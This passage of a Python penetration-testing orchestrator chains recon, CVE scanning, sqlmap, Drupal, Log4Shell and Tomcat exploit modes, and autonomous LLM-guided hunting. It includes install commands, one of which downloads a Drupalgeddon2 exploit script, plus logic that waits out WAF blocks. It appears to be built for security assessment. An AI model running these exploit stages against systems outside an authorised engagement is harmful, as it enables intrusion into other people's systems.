#!/usr/bin/env python3
from __future__ import annotations

"""
VAPT Orchestrator v4
Chains: recon → tech-CVE → JS analysis → secret hunt → param discovery →
        API fuzz → CORS check → vuln scan → browser scan → OOB → brain analysis → VAPT reports

Usage:
    python3 hunt.py --target example.com          Focused high-yield pipeline (SQLi/RCE/CMS/CVEs)
    python3 hunt.py --target x --quick            Quick focused scan
    python3 hunt.py --target x --full             Everything (state-changing exploit probes require --allow-destructive)
    python3 hunt.py --target x --autonomous       Bounded autonomous hunt
    python3 hunt.py --target x --recon-only       Recon only
    python3 hunt.py --target x --scan-only        Vuln scan only
    python3 hunt.py --target x --js-scan          JS analysis + secret extraction
    python3 hunt.py --target x --param-discover   Parameter discovery (Arjun + ParamSpider)
    python3 hunt.py --target x --api-fuzz         API endpoint brute (Kiterunner)
    python3 hunt.py --target x --secret-hunt      TruffleHog + GitHound secret scan
    python3 hunt.py --target x --cors-check       CORS misconfiguration check
    python3 hunt.py --target x --exploit          CMS exploit: Drupal (nuclei templates + CVE-2018-7600 PoC) + WP
    python3 hunt.py --target x --rce-scan         RCE: Log4Shell OOB + CVE-2017-12615 Tomcat PUT + JBoss admin
    python3 hunt.py --target x --sqlmap           sqlmap on SQLi candidates
    python3 hunt.py --target x --jwt-audit        JWT audit: alg=none, crack, RS256→HS256
    python3 hunt.py --target x --browser-scan     Real-browser validation phase
    python3 hunt.py --target x --skip xss         Skip XSS inside the focused/full vuln scan
    python3 hunt.py --target x --semgrep PATH     Semgrep static analysis on source dir
    python3 hunt.py --target x --source-audit PATH Deterministic source audit for high-impact issues
    python3 hunt.py --oob-setup                   Show interactsh OOB token for blind tests
    python3 hunt.py --target x --brain-only       Brain analysis on existing data
    python3 hunt.py --no-brain --target x         Tools only, skip AI
    python3 hunt.py --triage "finding text"       7-question gate on a finding
    python3 hunt.py --brain-next --target x       Ask brain: next best action?
    python3 hunt.py --status                      Pipeline status
    python3 hunt.py --repair-tools                Auto-install missing tools
    python3 hunt.py --setup-wordlists             Download/refresh wordlists
"""

import argparse
import concurrent.futures
import hashlib
import json
import os
import platform
import re
import signal
import subprocess
import sys
import shutil
import shlex
import threading
import ipaddress
import time
from datetime import datetime
from urllib.parse import urlsplit

import tool_resolution


# ── Whitebox integration (Task 22) ────────────────────────────────────────────

def _whitebox_cloud_dir(recon_dir) -> "Path | None":
    """Return the cloud audit directory for this target, or None if not run.

    Walks candidate paths from the given recon_dir upward so the lookup
    works whether recon_dir is a session path (.../sessions/<id>/) or the
    target-level root (.../recon/<domain>/).
    """
    from pathlib import Path as _P
    p = _P(recon_dir)
    # Try target-level (p itself, p.parent, p.parent.parent) for a 'cloud' subdir
    for candidate_root in (p, p.parent, p.parent.parent):
        sub = candidate_root / "cloud"
        if sub.is_dir():
            return sub
    return None


def _enrich_targets_with_whitebox_asset_feed(targets, recon_dir, target_domain: str | None = None):
    """Prepend internet-reachable cloud assets to the scan list, filtered to engagement scope.

    Resolves the asset feed via a candidate-path walk so this works whether
    recon_dir is a session path or the target-level root.

    Only DNS names within the target_domain tree are added.  Public IPs are
    added only when target_domain is None (caller opts in to IP-scope-bypass).
    """
    try:
        import json as _json
        from pathlib import Path as _P
        cloud_dir = _whitebox_cloud_dir(recon_dir)
        if cloud_dir is None:
            return targets
        asset_feed = cloud_dir / "correlation" / "asset_feed.json"
        if not asset_feed.exists():
            return targets
        extra: list[str] = []
        for a in _json.loads(asset_feed.read_text()):
            tags = a.get("tags") or {}
            if not tags.get("internet_reachable"):
                continue
            dns = a.get("public_dns")
            ip = a.get("public_ip")
            # Scope filter: only include DNS within the engagement target's domain tree
            if target_domain and dns:
                d = dns.lower().rstrip(".")
                t = target_domain.lower().rstrip(".")
                if d == t or d.endswith("." + t):
                    extra.append(dns)
            elif not target_domain and dns:
                extra.append(dns)
            # Public IPs only when no domain filter (explicit out-of-scope-safe default)
            if not target_domain and ip:
                extra.append(ip)
        if not extra:
            return targets
        # Prepend cloud-prioritized targets, deduplicating
        return list(dict.fromkeys(extra + list(targets)))
    except Exception:
        return targets


# ── Target type detection (FQDN / single IP / CIDR) ──────────────────────────

def detect_target_type(target: str) -> str:
    """Return 'cidr', 'ip', or 'domain'."""
    try:
        net = ipaddress.ip_network(target, strict=False)
        return "cidr" if net.num_addresses > 1 else "ip"
    except ValueError:
        return "domain"


def expand_cidr(cidr: str, max_hosts: int = 254) -> list[str]:
    """Expand CIDR to list of host IPs (up to max_hosts)."""
    try:
        net   = ipaddress.ip_network(cidr, strict=False)
        hosts = [str(h) for h in net.hosts()]
        return hosts[:max_hosts]
    except ValueError:
        return [cidr]


# ── Brain integration ─────────────────────────────────────────────────────────
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from brain import Brain
    _brain_import_err = None
except Exception as _brain_err:
    Brain = None
    _brain_import_err = _brain_err

_brain = None
_brain_warned = False
_RUNTIME_SESSION_IDS: dict[str, str | None] = {}


def init_brain(log_errors: bool = True):
    """Lazy-init Brain so simple commands like --help don't contact Ollama."""
    global _brain, _brain_warned, _brain_import_err

    if _brain is not None:
        return _brain
    if Brain is None:
        if log_errors and _brain_import_err and not _brain_warned:
            print(f"\033[1;33m[!] Brain not loaded: {_brain_import_err}\033[0m")
            _brain_warned = True
        return None

    try:
        _brain = Brain()
    except Exception as exc:
        # BRAIN_REQUIRE_PIN=1 (client/autonomous strict mode): a pinned-but-unavailable model raises
        # from the selector. That MUST hard-fail the run — NOT be swallowed into "brain disabled" and
        # continue on a different model (or the agent's own selector). Propagate under strict mode.
        if os.environ.get("BRAIN_REQUIRE_PIN", "").strip().lower() in ("1", "true", "yes", "on"):
            raise
        _brain_import_err = exc
        if log_errors and not _brain_warned:
            print(f"\033[1;33m[!] Brain not loaded: {_brain_import_err}\033[0m")
            _brain_warned = True
        return None
    return _brain

SCRIPT_DIR   = os.path.dirname(os.path.abspath(__file__))
BASE_DIR     = SCRIPT_DIR
TARGETS_DIR  = os.path.join(BASE_DIR, "targets")
RECON_DIR    = os.path.join(BASE_DIR, "recon")
FINDINGS_DIR = os.path.join(BASE_DIR, "findings")
REPORTS_DIR  = os.path.join(BASE_DIR, "reports")
# Set once, after the --cookie auth pre-flight, so generate_reports() can run the
# authenticated authz/IDOR/PII audit (authz_audit) without threading the cookie through
# the whole pipeline. Empty => unauthenticated run => the audit is skipped.
_AUTHED_COOKIE = ""
# --seed-urls: operator-supplied parameterized URLs forced into the sqli/param test set —
# the fix for WebForms (__doPostBack) / SPA apps whose GET endpoints the link-crawl can't find.
_SEED_URLS: list = []
# Primary target for this invocation, pinned after parse_args. Used by
# _wait_for_block_lift() to poll a WAF null-route back up after the watchdog
# records TARGET BLOCKED (v-next fix 2026-12-08). Empty => no wait possible.
_PRIMARY_TARGET = ""
WORDLIST_DIR = os.path.join(BASE_DIR, "wordlists")
HOME         = os.path.expanduser("~")
GOBIN        = os.path.join(HOME, "go", "bin")
TOOLS_DIR    = os.path.join(HOME, "tools")
REPO_TOOLS_DIR = os.path.join(BASE_DIR, "tools")
ACTIVE_PYTHON_BIN = os.path.dirname(os.path.abspath(sys.executable))

# ProjectDiscovery tools installed with ``go install`` must win over unrelated
# Homebrew/Python commands with the same name (notably ``httpx``) and stale brew
# copies (observed with nuclei v3.7.1 while ~/go/bin held v3.11.1).  Keep every
# other PATH entry, but make the engagement runtime deterministic.
_path_parts = [part for part in os.environ.get("PATH", "").split(os.pathsep) if part]
_preferred_bins = [path for path in (GOBIN, ACTIVE_PYTHON_BIN) if os.path.isdir(path)]
os.environ["PATH"] = os.pathsep.join(
    _preferred_bins + [part for part in _path_parts if part not in _preferred_bins]
)

# Timeouts (seconds)
# RECON_TIMEOUT is a baseline — hunt_target() scales it up for large targets
RECON_TIMEOUT      = 7200   # 2h default (was 1h — too short for gov.in-class targets)
RECON_TIMEOUT_MAX  = 21600  # 6h hard cap
# Env override: VIK_SCAN_TIMEOUT (preferred) or SCAN_TIMEOUT. Raised 5400→7200 for Cloudflare/WAF.
SCAN_TIMEOUT       = int(os.environ.get("VIK_SCAN_TIMEOUT") or os.environ.get("SCAN_TIMEOUT") or "7200")
CVE_HUNT_TIMEOUT   = 600
ZERO_DAY_TIMEOUT   = 900
JS_SCAN_TIMEOUT    = 1200
PARAM_TIMEOUT      = 900
API_FUZZ_TIMEOUT   = 1800
SECRET_TIMEOUT     = 600
CORS_TIMEOUT       = 600
SEMGREP_TIMEOUT    = 1200
WATCHDOG_INTERVAL  = 60
WATCHDOG_MAX_IDLE  = 5
WATCHDOG_DIAG_AT   = 3
WATCHDOG_MSF_IDLE  = 10
# Consecutive watchdog ticks of SYN_SENT-with-zero-ESTABLISHED (output also stalled)
# before declaring the target has BLOCKED us. A WAF/firewall that null-routes the source
# IP on a malicious-payload hit (e.g. Palo Alto threat-prevention block, typically a
# FIXED-duration block) leaves the scanner sending SYNs that get no SYN-ACK — the retry
# churn otherwise reads as "busy" forever, so the run banks false-negative "0 findings"
# against an unreachable host. 3 ticks (~3 min) avoids tripping on brief slowness.
WATCHDOG_BLOCK_TICKS = 3

# Per-call sqlmap timeouts already bound total runtime, so these caps exist only
# to keep a single phase from ballooning. When a cap actually drops candidates we
# emit a degradation marker so the report reflects partial coverage rather than
# silently over-reporting. (audit-fix findings 1/2)
SQLMAP_GET_MAX     = 20    # top GET candidates (db-named hosts prepended first)
# POST: 0 = iterate ALL discovered endpoints (per-call timeout bounds runtime).
SQLMAP_POST_MAX    = 0
# CORS: 0 = test ALL live URLs (env override CORS_MAX_URLS). (audit-fix finding 6)
CORS_MAX_URLS      = int(os.environ.get("CORS_MAX_URLS", "0") or "0")

# Colours
GREEN   = "\033[0;32m"
RED     = "\033[0;31m"
YELLOW  = "\033[1;33m"
CYAN    = "\033[0;36m"
MAGENTA = "\033[0;35m"
BLUE    = "\033[0;34m"
BOLD    = "\033[1m"
NC      = "\033[0m"

# ── Tool registry ─────────────────────────────────────────────────────────────
# Format: (name, binary_or_path, install_hint)
TOOL_REGISTRY = [
    # ── Core recon ──────────────────────────────────────────────────────────
    ("subfinder",         "subfinder",                                  "go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"),
    ("assetfinder",       "assetfinder",                                "go install github.com/tomnomnom/assetfinder@latest"),
    ("httpx",             f"{GOBIN}/httpx",                             "go install github.com/projectdiscovery/httpx/cmd/httpx@latest"),
    ("dnsx",              "dnsx",                                       "go install github.com/projectdiscovery/dnsx/cmd/dnsx@latest"),
    ("naabu",             "naabu",                                      "go install github.com/projectdiscovery/naabu/v2/cmd/naabu@latest"),
    ("cdncheck",          "cdncheck",                                   "go install github.com/projectdiscovery/cdncheck/cmd/cdncheck@latest"),
    ("nuclei",            f"{GOBIN}/nuclei",                            "go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"),
    ("ffuf",              "ffuf",                                       "go install github.com/ffuf/ffuf/v2@latest"),
    ("katana",            "katana",                                     "go install github.com/projectdiscovery/katana/cmd/katana@latest"),
    ("gau",               "gau",                                        "go install github.com/lc/gau/v2/cmd/gau@latest"),
    ("waybackurls",       "waybackurls",                                "go install github.com/tomnomnom/waybackurls@latest"),
    ("anew",              "anew",                                       "go install github.com/tomnomnom/anew@latest"),
    ("amass",             "amass",                                      "go install github.com/owasp-amass/amass/v4/...@master"),
    # ── Wildcard-safe resolve / TLS SAN / service banners (recon.sh callers) ─
    ("tlsx",              f"{GOBIN}/tlsx",                             "go install github.com/projectdiscovery/tlsx/cmd/tlsx@latest"),
    ("uncover",           f"{GOBIN}/uncover",                          "go install github.com/projectdiscovery/uncover/cmd/uncover@latest"),
    ("shuffledns",        f"{GOBIN}/shuffledns",                       "go install github.com/projectdiscovery/shuffledns/cmd/shuffledns@latest"),
    ("massdns",           "massdns",                                    "brew install massdns"),
    ("fingerprintx",      f"{GOBIN}/fingerprintx",                     "go install github.com/praetorian-inc/fingerprintx/cmd/fingerprintx@latest"),
    # ── Vulnerability scanners ──────────────────────────────────────────────
    ("dalfox",            "dalfox",                                     "go install github.com/hahwul/dalfox/v2@latest"),
    ("subzy",             "subzy",                                      "go install github.com/LukaSikic/subzy@latest"),
    ("nomore403",         f"{GOBIN}/nomore403",                        "go install github.com/devploit/nomore403@latest"),
    ("sqlmap",            "sqlmap",                                     "brew install sqlmap"),
    ("nmap",              "nmap",                                       "brew install nmap"),
    ("whatweb",           "whatweb",                                    "brew install whatweb"),
    # ── CMS auditing ────────────────────────────────────────────────────────
    ("metasploit",        "msfconsole",                                 "brew install --cask metasploit"),
    ("drupalgeddon2",     f"{REPO_TOOLS_DIR}/drupalgeddon2.py",         f'mkdir -p "{REPO_TOOLS_DIR}" && curl -sL https://raw.githubusercontent.com/pimps/CVE-2018-7600/master/drupa7-CVE-2018-7600.py -o "{REPO_TOOLS_DIR}/drupalgeddon2.py"'),
    # ── JS analysis ─────────────────────────────────────────────────────────
    ("jsluice",           f"{GOBIN}/jsluice",                          "go install github.com/BishopFox/jsluice/cmd/jsluice@latest"),
    ("trufflehog",        "trufflehog",                                 "brew install trufflehog"),
    ("gitleaks",          "gitleaks",                                   "brew install gitleaks"),
    ("syft",              "syft",                                       "brew install syft"),
    ("grype",             "grype",                                      "brew install grype"),
    ("secretfinder",      f"{TOOLS_DIR}/SecretFinder/SecretFinder.py", "git clone https://github.com/m4ll0k/SecretFinder.git ~/tools/SecretFinder"),
    ("xnLinkFinder",      "xnLinkFinder",                               "pip3 install xnLinkFinder"),
    ("waymore",           "waymore",                                    "pip3 install waymore"),
    # ── Parameter & API discovery ────────────────────────────────────────────
    ("arjun",             "arjun",                                      "pip3 install arjun"),
    ("paramspider",       "paramspider",                                "pip3 install git+https://github.com/devanshbatham/paramspider"),
    ("uro",               "uro",                                        "pip3 install 'uro>=1.0.2'"),
    ("kiterunner",        f"{GOBIN}/kiterunner",                       "go install github.com/assetnote/kiterunner/cmd/kiterunner@latest"),
    ("feroxbuster",       "feroxbuster",                                "brew install feroxbuster"),
    # ── OOB & secret scanning ───────────────────────────────────────────────
    ("interactsh-client", f"{GOBIN}/interactsh-client",                "go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest"),
    ("git-hound",         f"{GOBIN}/git-hound",                        "go install github.com/tillson/git-hound@latest"),
    ("gowitness",         "gowitness",                                  "download the official v3 binary from https://github.com/sensepost/gowitness/releases"),
    # ── Static analysis ─────────────────────────────────────────────────────
    ("semgrep",           "semgrep",                                    "pip3 install semgrep"),
    # ── Auth testing ────────────────────────────────────────────────────────
    ("jwt_tool",          f"{HOME}/jwt_tool/jwt_tool.py",               "git clone https://github.com/ticarpi/jwt_tool.git ~/jwt_tool"),
    # ── JS-rendered form extraction ──────────────────────────────────────────
    ("browser-use",       "playwright",                                 'pip install "browser-use>=0.1.40" playwright langchain-anthropic && playwright install chromium'),
    ("lightpanda",        f"{TOOLS_DIR}/lightpanda/lightpanda",          "see _install_lightpanda()"),
]

TOOL_LIST = [t[0] for t in TOOL_REGISTRY]
AUTO_INSTALL_SYSTEM_TOOLS = {
    "arjun", "feroxbuster", "metasploit", "massdns", "nmap", "paramspider",
    "semgrep", "sqlmap", "trufflehog", "uro", "whatweb", "waymore", "xnLinkFinder",
}
SKIP_ALIASES = {
    "js": "js_analysis",
    "secrets": "secret_hunt",
    "params": "param_discovery",
    "api": "api_fuzz",
    "cms": "cms_exploit",
    "rce": "rce_scan",
    "jwt": "jwt_audit",
    "cve": "cve_hunt",
    "browser": "browser_scan",
    "deserialization": "deserialize",
    "supply_chain": "supplychain",
    "report": "reports",
}

DEFAULT_AUTONOMOUS_STEPS = 6
AUTONOMOUS_AI_TECHS = {
    "anythingllm", "dify", "flowise", "langchain", "langflow",
    "librechat", "mcp", "mcp sse", "n8n", "ollama", "vllm",
}
AUTONOMOUS_CMS_TECHS = {
    "drupal", "joomla", "magento", "opencart", "prestashop",
    "typo3", "wordpress",
}
AUTONOMOUS_RCE_TECHS = {
    "confluence", "glassfish", "jboss", "langflow", "log4j",
    "log4shell", "ollama", "spring", "struts", "tomcat",
    "weblogic", "websphere", "wildfly",
}
AUTONOMOUS_AUTH_TECHS = {
    "anythingllm", "auth0", "dify", "flowise", "jwt",
    "keycloak", "langflow", "librechat", "mcp", "mcp sse", "oauth",
    "okta", "n8n",
}
AUTONOMOUS_STEP_BASE_PRIORITY = {
    "rce_scan": 100,
    "cms_exploit": 96,
    "cve_hunt": 92,
    "api_fuzz": 88,
    "sqlmap": 84,
    "scan": 80,
    "jwt_audit": 64,
    "zero_day": 60,
    "param_discovery": 42,
    "secret_hunt": 36,
    "js_analysis": 32,
    "cors": 20,
}


# ── Process Watchdog ───────────────────────────────────────────────────────────
class ProcessWatchdog:
    """
    Daemon thread that watches a running subprocess + output file.

    Every `interval` seconds it checks whether the output file has grown.
    If the watched phase shows no meaningful progress for `max_stale`
    consecutive checks (default: 5 checks × 60 s = 5 minutes idle), it kills the
    process group with SIGKILL and asks Brain for a verdict.

    Usage:
        proc = _fork_safe_spawn(cmd, shell=True)   # fork-safe (posix_spawn) launch
        wd = ProcessWatchdog(proc, watch_file, phase="RECON")
        proc.wait()
        wd.stop()
    """
    def __init__(
        self,
        proc: subprocess.Popen,
        watch_file: str,
        phase: str = "PROCESS",
        interval: int = WATCHDOG_INTERVAL,
        max_stale: int = WATCHDOG_MAX_IDLE,
        diag_at: int = WATCHDOG_DIAG_AT,
        command: str = "",
        effective_path: str = "",
    ):
        self.proc        = proc
        # audit-fix (finding 4): pin the child's process-group id at construction.
        # Children are launched via setsid (run_cmd / _fork_safe_spawn), so the
        # child pid == its pgid. Pinning it now means _kill_proc never re-derives
        # the pgid from a pid that a concurrent reap may have recycled to an
        # unrelated process — closing the PID-reuse TOCTOU that could killpg a
        # bystander group. Falls back to proc.pid (its own pgid under setsid).
        try:
            self._orig_pgid = os.getpgid(proc.pid)
        except Exception:
            self._orig_pgid = proc.pid
        self.watch_file  = watch_file
        self.phase       = phase
        self.interval    = interval
        self.max_stale   = max_stale
        self.command     = command
        self.effective_path = effective_path
        self._file_meta: dict = {}
        self._last_growth_at = None
        self._last_activity_at = None
        self._last_proc_signature = ""
        self._last_descendant_summary = "(not sampled yet)"
        self._last_cpu_times: dict = {}
        self._last_socket_signature = ""
        self._last_socket_summary = "(not sampled yet)"
        self._last_syn_sent = 0          # block-detection: SYN_SENT count last tick
        self._last_established = 0        # block-detection: ESTABLISHED count last tick
        self._block_count = 0             # consecutive ticks of SYN_SENT-with-no-ESTABLISHED
        self.diag_at    = diag_at   # stale_count at which brain diagnoses (default 3 min)
        self.killed     = False
        self.blocked    = False     # set True if the target null-routed us (WAF/firewall IP-block)
        self._stop_evt  = threading.Event()
        self._thread    = threading.Thread(target=self._run, daemon=True,
                                           name=f"watchdog-{phase}")
        self._thread.start()

    def stop(self) -> None:
        """Signal the watchdog to stop (call after proc.wait())."""
        self._stop_evt.set()
        self._thread.join(timeout=5)

    def _measure(self) -> int:
        """Return total bytes of all files in the watched path (recursive)."""
        try:
            if os.path.isdir(self.watch_file):
                total = 0
                for root, _, files in os.walk(self.watch_file):
                    for fname in files:
                        try:
                            total += os.path.getsize(os.path.join(root, fname))
                        except OSError:
                            pass
                return total
            return os.path.getsize(self.watch_file)
        except OSError:
            return -1

    def _rel_watch_path(self, path: str) -> str:
        base = self.watch_file if os.path.isdir(self.watch_file) else os.path.dirname(self.watch_file)
        try:
            return os.path.relpath(path, base)
        except Exception:
            return os.path.basename(path)

    def _snapshot_files(self) -> dict:
        snapshot = {}
        try:
            paths = []
            if os.path.isdir(self.watch_file):
                for root, _, files in os.walk(self.watch_file):
                    for fname in files:
                        paths.append(os.path.join(root, fname))
            else:
                paths = [self.watch_file]

            for fp in paths:
                try:
                    snapshot[fp] = {
                        "size": os.path.getsize(fp),
                        "mtime": os.path.getmtime(fp),
                    }
                except OSError:
                    pass
        except OSError:
            pass
        return snapshot

    def _detect_file_activity(self) -> tuple[bool, bool, list, list]:
        """Track strong growth and weaker file churn separately."""
        snapshot = self._snapshot_files()
        grew = False
        changed = False
        grew_files = []
        changed_files = []

        for fp, meta in snapshot.items():
            prev = self._file_meta.get(fp)
            rel = self._rel_watch_path(fp)
            if prev is None:
                changed = True
                changed_files.append(f"NEW {rel}")
                if meta["size"] > 0:
                    grew = True
                    grew_files.append(rel)
                continue

            if meta["size"] > prev["size"]:
                grew = True
                grew_files.append(rel)

            if meta["size"] != prev["size"] or meta["mtime"] > prev["mtime"] + 0.000001:
                changed = True
                changed_files.append(rel)

        for fp in self._file_meta:
            if fp not in snapshot:
                changed = True
                changed_files.append(f"REMOVED {self._rel_watch_path(fp)}")

        self._file_meta = snapshot
        now = time.time()
        if grew:
            self._last_growth_at = now
            self._last_activity_at = now
        elif changed:
            self._last_activity_at = now

        return grew, changed, grew_files[:3], changed_files[:5]

    @staticmethod
    def _parse_ps_time(value: str) -> float:
        """Parse ps time strings like MM:SS.xx, HH:MM:SS, or DD-HH:MM:SS."""
        if not value:
            return 0.0
        days = 0
        if "-" in value:
            day_str, value = value.split("-", 1)
            try:
                days = int(day_str)
            except ValueError:
                days = 0
        parts = value.split(":")
        try:
            if len(parts) == 3:
                hours = int(parts[0])
                minutes = int(parts[1])
                seconds = float(parts[2])
            elif len(parts) == 2:
                hours = 0
                minutes = int(parts[0])
                seconds = float(parts[1])
            else:
                hours = 0
                minutes = 0
                seconds = float(parts[0])
        except ValueError:
            return 0.0
        return days * 86400 + hours * 3600 + minutes * 60 + seconds

    def _socket_status(self, tracked_pids: set[int]) -> tuple[bool, bool, str]:
        """Return (active_sockets, changed, summary) for TCP sockets held by tracked pids."""
        if not tracked_pids:
            return False, False, "(no tracked pids)"
        try:
            # Fork-safe: run_capture launches via os.posix_spawn (NOT fork()+exec), so it never
            # runs Apple Network.framework's pthread_atfork child handler that SIGSEGVs the forked
            # child at 0.0s on macOS. This sampler fires every `interval`s while the parent holds
            # live Network.framework state, so a subprocess.check_output here crashed (rc=-11)
            # constantly — one Python crash report per tick. See test_watchdog_lsof_fork_safety.py.
            res = run_capture(
                ["lsof", "-nP", "-a", "-p", ",".join(str(pid) for pid in sorted(tracked_pids)), "-iTCP"],
                shell=False, merge_stderr=False, timeout=15,
            )
            lsof_out = "" if res.get("timed_out") else res["stdout"]
        except Exception as exc:
            summary = f"(lsof failed: {exc})"
            self._last_socket_summary = summary
            return False, False, summary

        entries = []
        counts = {}
        nl_counts = {}   # non-loopback only — used for TARGET-BLOCK detection
        active = False
        for idx, line in enumerate(lsof_out.splitlines()):
            if idx == 0 or not line.strip():
                continue
            state = ""
            if "(" in line and line.rstrip().endswith(")"):
                state = line.rsplit("(", 1)[-1].rstrip(")")
            if state:
                counts[state] = counts.get(state, 0) + 1
                entries.append(line.strip())
                if state in ("ESTABLISHED", "SYN_SENT", "SYN_RECV"):
                    active = True
                # Block-detection counts EXCLUDE loopback/control sockets (the Ollama brain,
                # local proxies, interactsh/OOB helpers): a localhost ESTABLISHED must not
                # MASK a real target block, and loopback churn must not fake target activity.
                _addr = next((p for p in line.split() if "->" in p), "")
                _remote = _addr.split("->", 1)[1].lower() if _addr else ""
                _loopback = ("127.", "[::1]", "::1", "localhost", "[fe80", "fe80",
                             "[::ffff:127.", "::ffff:127.")   # incl. IPv4-mapped localhost
                if _remote and not _remote.startswith(_loopback):
                    nl_counts[state] = nl_counts.get(state, 0) + 1

        signature = "\n".join(entries)
        changed = bool(signature) and signature != self._last_socket_signature
        self._last_socket_signature = signature

        # Block-detection signals (NON-LOOPBACK only): a healthy scan ESTABLISHES
        # connections to the target; a null-route leaves only SYN_SENT (no SYN-ACK).
        self._last_syn_sent = nl_counts.get("SYN_SENT", 0)
        self._last_established = nl_counts.get("ESTABLISHED", 0)

        if counts:
            summary = ", ".join(f"{state}={counts[state]}" for state in sorted(counts))
        else:
            summary = "(no tcp sockets)"
        self._last_socket_summary = summary
        return active, changed, summary

    def _descendant_status(self) -> tuple[bool, bool, str, bool, bool, bool, str]:
        """Return process activity signals for the subprocess tree."""
        try:
            # Fork-safe (same macOS Network.framework atfork SIGSEGV as _socket_status): this
            # process-tree sampler also fires every tick, so it must use os.posix_spawn, not
            # subprocess.check_output's fork()+exec. See test_watchdog_lsof_fork_safety.py.
            res = run_capture(
                ["ps", "-axo", "pid=,ppid=,%cpu=,state=,etime=,time=,command="],
                shell=False, merge_stderr=False, timeout=15,
            )
            ps_out = "" if res.get("timed_out") else res["stdout"]
        except Exception as exc:
            summary = f"(ps failed: {exc})"
            self._last_descendant_summary = summary
            return False, False, summary, False, False, False, "(ps unavailable)"

        rows = []
        for line in ps_out.splitlines():
            parts = line.strip().split(None, 6)
            if len(parts) < 7:
                continue
            try:
                rows.append({
                    "pid": int(parts[0]),
                    "ppid": int(parts[1]),
                    "cpu": float(parts[2]),
                    "state": parts[3],
                    "etime": parts[4],
                    "cputime": self._parse_ps_time(parts[5]),
                    "command": parts[6],
                })
            except ValueError:
                continue

        tracked = {self.proc.pid}
        changed = True
        while changed:
            changed = False
            for row in rows:
                if row["ppid"] in tracked and row["pid"] not in tracked:
                    tracked.add(row["pid"])
                    changed = True

        descendants = [row for row in rows if row["pid"] in tracked]
        descendants.sort(key=lambda item: (item["pid"] != self.proc.pid, item["pid"]))

        busy = False
        cpu_advanced = False
        current_cpu_times = {}
        signature_bits = []
        summary_lines = []
        for row in descendants:
            signature_bits.append(f"{row['pid']}:{row['ppid']}:{row['state']}:{row['command']}")
            summary_lines.append(
                f"  pid={row['pid']} ppid={row['ppid']} cpu={row['cpu']:.1f} "
                f"state={row['state']} etime={row['etime']} cputime={row['cputime']:.2f}s "
                f"cmd={row['command'][:120]}"
            )
            prev_cpu = self._last_cpu_times.get(row["pid"], 0.0)
            current_cpu_times[row["pid"]] = row["cputime"]
            if row["cputime"] > prev_cpu + 0.05:
                cpu_advanced = True
            if row["cpu"] >= 0.5 or row["state"] in ("R", "D", "U"):
                busy = True

        self._last_cpu_times = current_cpu_times
        signature = "\n".join(signature_bits)
        proc_changed = bool(signature) and signature != self._last_proc_signature
        self._last_proc_signature = signature
        summary = "\n".join(summary_lines) if summary_lines else "(no descendants found)"
        self._last_descendant_summary = summary
        socket_active, socket_changed, socket_summary = self._socket_status(tracked)
        return busy, proc_changed, summary, cpu_advanced, socket_active, socket_changed, socket_summary

    def _kill_proc(self) -> None:
        """Kill the entire process group so all shell children die too.

        audit-fix (finding 4): poll() FIRST. ``Popen.poll()`` is authoritative
        and reaps the child under its own lock; once it returns non-None the pid
        (and its setsid pgid) may be recycled by the OS, so deriving/killing a
        pgid afterwards races a bystander. If the process already exited we mark
        killed and return without signalling anything. Otherwise we killpg the
        pgid PINNED at construction (never re-derived from a possibly-recycled
        pid).
        """
        if self.proc.poll() is not None:
            self.killed = True
            return
        try:
            os.killpg(self._orig_pgid, signal.SIGKILL)
        except Exception:
            try:
                self.proc.kill()
            except Exception:
                pass
        self.killed = True

    def _run(self) -> None:
        stale_count = 0
        start_time  = time.time()

        # Seed the per-file size snapshot BEFORE the first sleep so we have
        # a clean baseline that ignores any file clears that happened at phase
        # start (e.g. `: > httpx_full.txt`).
        self._detect_file_activity()   # seeds the baseline snapshot

        # wait for the first interval before first check
        if self._stop_evt.wait(self.interval):
            return

        while not self._stop_evt.is_set():
            # If process already finished, nothing to watchdog
            if self.proc.poll() is not None:
                break

            elapsed      = int(time.time() - start_time)
            current_size = self._measure()

            grew, changed, grew_files, changed_files = self._detect_file_activity()
            busy, proc_changed, proc_summary, cpu_advanced, socket_active, socket_changed, socket_summary = self._descendant_status()

            growth_age = (
                int(time.time() - self._last_growth_at)
                if self._last_growth_at is not None else None
            )

            if grew:
                stale_count = 0
                mode = "growing"
                detail = ", ".join(grew_files) if grew_files else "new output bytes detected"
            elif busy or cpu_advanced or changed or proc_changed or socket_changed:
                stale_count = 0 if (busy or cpu_advanced or socket_changed) else max(0, stale_count - 1)
                mode = "busy"
                detail_parts = []
                if changed_files:
                    detail_parts.append("files: " + ", ".join(changed_files))
                if proc_changed:
                    detail_parts.append("child process tree changed")
                if busy:
                    detail_parts.append("process runnable / consuming CPU")
                if cpu_advanced:
                    detail_parts.append("CPU time advanced")
                if socket_changed:
                    detail_parts.append("TCP socket activity changed")
                if socket_active:
                    detail_parts.append("tcp: " + socket_summary)
                detail = "; ".join(detail_parts) if detail_parts else "background activity without file growth"
            else:
                stale_count += 1
                mode = "idle"
                detail = "no file growth, cpu progress, socket churn, or process-tree changes"
                if socket_active:
                    detail += f"; waiting on {socket_summary}"

            if _brain and _brain.enabled:
                _brain.watchdog_status(
                    self.phase, elapsed, current_size, stale_count, self.max_stale,
                    mode=mode, detail=detail, last_growth_age=growth_age
                )
            else:
                colour = MAGENTA if mode == "growing" else CYAN if mode == "busy" else YELLOW
                print(
                    f"{colour}[Watchdog/{self.phase}] {elapsed}s | mode={mode} | "
                    f"idle={stale_count}/{self.max_stale} | bytes={current_size:,} | {detail}{NC}",
                    flush=True,
                )

            # ── Target-block detection ──────────────────────────────────────────
            # Sustained SYN_SENT with ZERO ESTABLISHED (output also stalled) means the
            # target stopped answering our SYNs — a WAF/firewall IP-block (e.g. Palo Alto
            # threat-prevention null-routes the source IP for a FIXED window when it sees a
            # malicious payload). The retry churn reads as "busy" to the heuristics above, so
            # without this the run grinds for hours and banks a FALSE-NEGATIVE "0 findings"
            # against an unreachable host. Abort the phase and mark coverage UNRELIABLE.
            if (not grew) and self._last_syn_sent > 0 and self._last_established == 0:
                self._block_count += 1
            else:
                self._block_count = 0
            if self._block_count >= WATCHDOG_BLOCK_TICKS:
                if self._stop_evt.is_set() or self.proc.poll() is not None:
                    break
                blocked_secs = self._block_count * self.interval
                print(
                    f"\033[0;31m\033[1m[Watchdog/{self.phase}] TARGET BLOCKED — "
